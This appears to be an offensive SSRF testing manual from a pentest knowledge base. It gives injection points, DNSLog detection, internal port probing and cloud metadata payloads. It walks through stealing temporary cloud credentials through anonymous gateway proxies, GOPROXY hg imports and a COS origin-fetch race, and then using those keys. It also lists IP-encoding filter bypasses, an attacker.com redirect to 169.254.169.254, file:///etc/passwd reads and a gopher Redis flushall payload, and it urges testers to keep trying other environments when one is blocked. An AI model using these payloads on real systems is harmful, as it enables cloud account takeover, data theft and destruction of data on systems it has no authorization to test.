> Search the short table by title for "cloud vendor metadata path difference" and "public GOPROXY". The English supplement / appendix has been cut; the cloud metadata path difference and the bypasses are still in the upper half.

## I. Original Knowledge Base

# SSRF Test Manual

## Common Injection Points

```
Image/file URL parameters: imageUrl=, fileUrl=, url=, link=, targetUrl=
Preview/load functionality: preview=, fetch=, load=, callback=
Webhook: webhook_url=, notify_url=, redirect_url=
PDF/screenshot generation: pass a URL to generate a screenshot
Model/gateway proxy: the path carries proxy, the parameters are still targetUrl / url / callback
```

## Detection Payload

### Verify with DNSLog (no echo)

```bash
# Get a dnslog domain: dnslog.cn / ceye.io / interact.sh
DNSLOG="your-unique-id.dnslog.cn"

# Send the request
curl "https://target.com/api/preview?url=http://$DNSLOG/test"

# Go to the dnslog platform and check whether there is a DNS query record
# There is a record → SSRF exists
```

### Internal Network Probing (after SSRF is confirmed)

```bash
# Probe the common internal IP ranges
for ip in 192.168.1.{1..254}; do
  echo "?url=http://$ip"
done

# Probe the ports of the internal services
?url=http://192.168.1.1:6379/   # Redis
?url=http://192.168.1.1:27017/  # MongoDB
?url=http://192.168.1.1:8080/   # internal Web
?url=http://192.168.1.1:22/     # SSH (judge by the response time)
```

### Cloud Service Metadata (key focus)

```bash
# AWS EC2 Metadata (severe impact, can obtain IAM credentials)
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Domestic cloud ECS metadata
?url=http://100.100.100.200/latest/meta-data/
?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/

# GCP Metadata
?url=http://metadata.google.internal/computeMetadata/v1/

# Cloud vendors (once the directory works you still have to fetch the keys, see "cloud vendor metadata path difference" below)
?url=http://cloud-vendor-metadata-domain/latest/meta-data/
?url=http://cloud-vendor-metadata-domain/latest/meta-data/cam/security-credentials/
?url=http://cloud-vendor-metadata-domain/latest/meta-data/cam/service-role-security-credentials/<ROLE>
?url=http://169.254.169.254/latest/meta-data/
```

### Cloud Vendor Metadata Path Difference / The Loopback Is Blocked but the Metadata Is Not / Cloud Development Anonymous Proxy (the short table has a pointer)

Recognise: cloud vendor metadata; or a cloud development / HTTP gateway whose path carries `proxy` and whose parameters are `targetUrl` / `url` / `callback`; with an anonymous login (`signin/anonymously` style) you can get a token.

Attack:

1. **Filter control.** First fire `http://127.0.0.1/`, then fire `http://cloud-vendor-metadata-domain/latest/meta-data/` and `http://169.254.169.254/latest/meta-data/`. A 403 on the loopback, `Forbidden Loopback`, does not mean the metadata is blocked too. If only the loopback string is filtered and the cloud metadata domain is not re-checked against the resolved IP, keep going.
2. **Key path.** Once the directory works, first read the role name (the list under `cam/security-credentials/`). Then get the temporary key: `cam/security-credentials/<role>` often 404s, **you must fire** `cam/service-role-security-credentials/<role>` as well. Following the AWS `iam/security-credentials/` recipe and stopping at the 404 means you miss the key.
3. **The anonymous gateway as an entry point.** The official demo environment and the token obtained from an anonymous login are **not treated as "already logged in, within your permissions"**. Use it to fire the `*proxy*` URL parameters. The same interface may be disabled in another environment, switch environments and keep trying, do not treat one disabled instance as the whole product being safe.
4. **The open proxy with a fixed POST.** Firing the metadata directly and getting 405 (IMDS only accepts GET) does not mean there is no hole. First fire a public 302 (`redirect-to` style) pointing the Location at `http://100.100.100.200/latest/meta-data/ram/security-credentials/<role>`, so that the proxy follows the redirect and switches to GET. Domestic clouds list the roles under `ram/security-credentials/`. Use the key to call STS GetCallerIdentity.

Counts as: the metadata body is echoed, or you get `TmpSecretId` / `TmpSecretKey` / `Token`, and then use those three to call the cloud API (`GetCallerIdentity` style) and match the main account. A 403 on ListBuckets is not the end, sign CLS `DescribeConfigs` to look at the collection config / topics. Only reading instance-id, a 404 on the key, or the call not going through → does not count yet.

False positives: the proxy only allows a whitelist of model vendors and the metadata is also 403; the anonymous access is enabled but the proxy is closed to it; the key is a narrow role and you have not proven it can call any cloud API (half a finding, do not shout about taking over the whole account). A miss on a single site does not remove this line from the short table.

This is not a duplicate of the general "SSRF hits `169.254.169.254`": what this entry adds is **the vendor key path difference + the split between loopback and metadata filtering + the anonymous gateway as an entry point**. A public GOPROXY is not a step of this shot, see the next section.

### Public GOPROXY (the short table has a pointer)

Recognise: a public GOPROXY (`/go/`, the module `/@v/list`) does a `?go-get=1` on the module path and then follows the VCS. It is **not** the cloud development `*proxy*` from the previous section.

Attack (without logging in):

1. Write the module path as your own domain.  
2. On the page, `go-import` uses **hg** + `http://cloud-vendor-metadata-domain/...` (git HTTPS often times out).  
3. RFC1918 Forbidden does not mean the metadata domain is blocked too. Once the directory works, the key goes through `cam/service-role-security-credentials/<role>` (same as step 2 in the previous section).

Counts as: hg errors out / echoes the metadata or the temporary key, then GetCallerIdentity gives out the AccountId.

False positives: it is not a GOPROXY / the module path does not `go-get`; the metadata domain is blocked too (not just Forbidden RFC1918); hg does not follow either and no key comes out; the key does not work. A miss on a single site does not remove this line from the short table.

## Bypass Techniques

```bash
# Bypass the IP blacklist
http://127.0.0.1/    → http://2130706433/       # decimal IP
                     → http://0177.0.0.1/        # octal
                     → http://0x7f000001/         # hexadecimal
                     → http://127.1/             # short form

# Bypass the localhost filter
http://localhost/    → http://[::1]/             # IPv6
                     → http://127.0.0.1.xip.io/ # DNS resolves to 127

# Protocol switch
http://internal-host/ → file:///etc/passwd
                      → gopher://127.0.0.1:6379/_*1... (hits Redis)
                      → dict://127.0.0.1:6379/info

# URL redirect bypass
Stand up a redirect service: http://attacker.com/redirect → 302 → http://169.254.169.254/
```

### COS Origin-Fetch Race (fire it only once you have seen the origin fetch)

Recognise: the business fetches objects from COS/OSS, the bucket is configured with "fetch from origin if the object does not exist" pointing at an origin you control; and you can still PUT and DELETE the **same key**. Do not fire empty shots without an origin-fetch configuration.

Attack:

1. Point the origin fetch at your own site, and on the origin 302 to the metadata or the internal network.  
2. On the same key, PUT (the object is there during the check, no origin fetch) and DELETE (the object is gone on the real GET → the origin fetch follows the 302) at the same time. For concurrency see `race-condition-test.md`.  
3. See whether the business download/import reaches your origin or the internal network.

Counts as: the business side reaches the internal network / the metadata (echo, out-of-band, or in the import result). Only proving that the origin fetch can be configured, without reaching the internal network → does not count.

False positives: the origin fetch does not follow the 302; the check and the download hit the same cached moment; you do not control the origin-fetch target. It does not go into the short table (you have to be able to configure the origin fetch yourself, it is narrow).

## Hitting Internal Services with the gopher Protocol

```bash
# Hit Redis (write a webshell or a scheduled task)
# gopher://127.0.0.1:6379/_RESP-encoded command
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# Tool to generate the gopher payload
# gopherus: python gopherus.py --exploit redis
```

---
